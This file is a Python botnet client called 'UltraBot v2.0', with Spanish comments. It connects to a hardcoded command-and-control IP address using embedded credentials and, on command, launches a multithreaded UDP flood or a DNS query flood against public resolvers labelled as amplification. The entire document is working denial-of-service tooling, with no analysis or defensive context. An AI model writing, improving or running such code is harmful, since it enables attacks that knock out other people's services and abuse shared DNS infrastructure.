#!/usr/bin/env python3
import socket
import time
import random
import threading
import select
import sys

# CONFIG
CNC_IP = "172.96.140.62"
CNC_PORT = 14038
USER = "rockyy"
PASS = "rockyy123"

class UltraBot:
    def __init__(self):
        self.udp_sockets = []
        self.running = True
    
    def create_udp_sockets(self, count=50):
        """Crear múltiples sockets UDP reutilizables"""
        for _ in range(count):
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024*1024)  # 1MB buffer
            self.udp_sockets.append(sock)
    
    def udp_nuke(self, target, port, duration):
        """UDP Flood optimizado - ALTO MBPS"""
        print(f"[⚡] UDP NUKE: {target}:{port} {duration}s")
        
        if not self.udp_sockets:
            self.create_udp_sockets(50)
        
        end_time = time.time() + int(duration)
        packet_size = 1400
        packets_sent = 0
        
        # Datos pre-generados para velocidad
        payloads = [random._urandom(packet_size) for _ in range(10)]
        
        def flood_worker(sock, worker_id):
            nonlocal packets_sent
            local_sent = 0
            
            while time.time() < end_time and self.running:
                try:
                    # Enviar en ráfagas de 100 paquetes
                    for _ in range(100):
                        sock.sendto(payloads[local_sent % 10], (target, int(port)))
                        local_sent += 1
                    
                    # Estadísticas cada 10,000 paquetes
                    if local_sent % 10000 == 0:
                        with threading.Lock():
                            packets_sent += 10000
                        mbps = (10000 * packet_size * 8) / 1_000_000
                        print(f"[UDP-{worker_id}] +10k packets | ~{mbps:.1f} Mbps")
                        
                except Exception as e:
                    # Recrear socket si falla
                    try:
                        sock.close()
                    except:
                        pass
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024*1024)
        
        # Lanzar hilos por cada socket
        threads = []
        for i, sock in enumerate(self.udp_sockets):
            t = threading.Thread(target=flood_worker, args=(sock, i))
            t.daemon = True
            t.start()
            threads.append(t)
        
        # Esperar tiempo del ataque
        time.sleep(int(duration))
        
        # Calcular estadísticas finales
        total_mb = (packets_sent * packet_size) / 1_000_000
        avg_mbps = (total_mb * 8) / int(duration)
        
        print(f"[✓] UDP NUKE COMPLETED")
        print(f"    Total packets: {packets_sent:,}")
        print(f"    Total data: {total_mb:.2f} MB")
        print(f"    Average: {avg_mbps:.2f} Mbps")
    
    def dns_magnifier(self, target, port, duration):
        """DNS Amplification MASIVO"""
        print(f"[🌪️] DNS MAGNIFIER: {target}:{port} {duration}s")
        
        # Lista de DNS resolvers óptimos para amplificación
        dns_servers = [
            "8.8.8.8", "8.8.4.4",           # Google - Respuestas grandes
            "1.1.1.1", "1.0.0.1",           # Cloudflare
            "9.9.9.9", "149.112.112.112",   # Quad9
            "208.67.222.222", "208.67.220.220",  # OpenDNS
            "64.6.64.6", "64.6.65.6",       # Verisign
        ]
        
        # Consultas DNS que generan respuestas ENORMES
        queries = [
            # ANY query para google.com (respuesta gigante)
            bytes.fromhex("00000100000100000000000006676f6f676c6503636f6d0000ff0001"),
            # TXT query
            bytes.fromhex("00000100000100000000000006676f6f676c6503636f6d0000100001"),
            # MX query  
            bytes.fromhex("00000100000100000000000006676f6f676c6503636f6d00000f0001"),
        ]
        
        end_time = time.time() + int(duration)
        queries_sent = 0
        
        def dns_worker(worker_id):
            nonlocal queries_sent
            local_queries = 0
            
            while time.time() < end_time and self.running:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    sock.settimeout(0.01)
                    
                    # Enviar múltiples consultas
                    for _ in range(20):
                        server = random.choice(dns_servers)
                        query = random.choice(queries)
                        sock.sendto(query, (server, 53))
                        local_queries += 1
                    
                    sock.close()
                    
                    # Log cada 500 consultas
                    if local_queries % 500 == 0:
                        with threading.Lock():
                            queries_sent += 500
                        print(f"[DNS-{worker_id}] +500 queries sent")
                    
                except:
                    pass
        
        # Lanzar 400 workers DNS
        for i in range(400):
            t = threading.Thread(target=dns_worker, args=(i,))
            t.daemon = True
            t.start()
        
        time.sleep(int(duration))
        
        # Estadísticas DNS
        avg_response_size = 4000  # ~4KB por respuesta amplificada
        estimated_traffic = (queries_sent * avg_response_size) / 1_000_000  # MB
        estimated_mbps = (estimated_traffic * 8) / int(duration)
        
        print(f"[✓] DNS MAGNIFIER COMPLETED")
        print(f"    Queries sent: {queries_sent:,}")
        print(f"    Estimated amplified traffic: {estimated_traffic:.2f} MB")
        print(f"    Estimated power: {estimated_mbps:.2f} Mbps")
    
    def handle_command(self, cmd):
        """Manejar comandos del CNC"""
        try:
            parts = cmd.split()
            if len(parts) != 4:
                return
            
            method = parts[0]
            target = parts[1]
            port = parts[2]
            duration = parts[3]
            
            if method == ".udp":
                threading.Thread(target=self.udp_nuke, args=(target, port, duration), daemon=True).start()
            elif method == ".dns":
                threading.Thread(target=self.dns_magnifier, args=(target, port, duration), daemon=True).start()
            elif method == ".tcp":
                print(f"[!] TCP method available - use .udp or .dns for maximum power")
                
        except Exception as e:
            print(f"[!] Command error: {e}")

def main():
    bot = UltraBot()
    
    print("""
    ╔══════════════════════════╗
    ║    ULTRA BOT v2.0        ║
    ║    UDP: 50 sockets       ║
    ║    DNS: 400 workers      ║
    ║    HIGH MBPS GUARANTEED  ║
    ╚══════════════════════════╝
    """)
    
    while True:
        try:
            # Conectar al CNC
            sock = socket.socket()
            sock.settimeout(10)
            sock.connect((CNC_IP, CNC_PORT))
            
            # Autenticar
            sock.send(f"BOT|{USER}|{PASS}\n".encode())
            resp = sock.recv(1024).decode()
            
            if not resp.startswith("OK|"):
                print(f"[!] Auth failed: {resp}")
                sock.close()
                time.sleep(5)
                continue
            
            bot_id = resp.split("|")[1]
            print(f"[✓] Connected as {bot_id}")
            
            # Loop principal
            while True:
                try:
                    ready = select.select([sock], [], [], 1)
                    if ready[0]:
                        data = sock.recv(4096).decode().strip()
                        
                        if not data:
                            break
                        
                        if data == "PING":
                            sock.send(b"PONG\n")
                        elif data.startswith("."):
                            print(f"[>] Command: {data}")
                            bot.handle_command(data)
                            
                except Exception as e:
                    print(f"[!] Connection error: {e}")
                    break
                    
            sock.close()
            
        except ConnectionRefusedError:
            print("[!] CNC offline, retry in 5s...")
            time.sleep(5)
        except Exception as e:
            print(f"[!] Error: {e}")
            time.sleep(3)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Bot stopped")
        sys.exit(0)
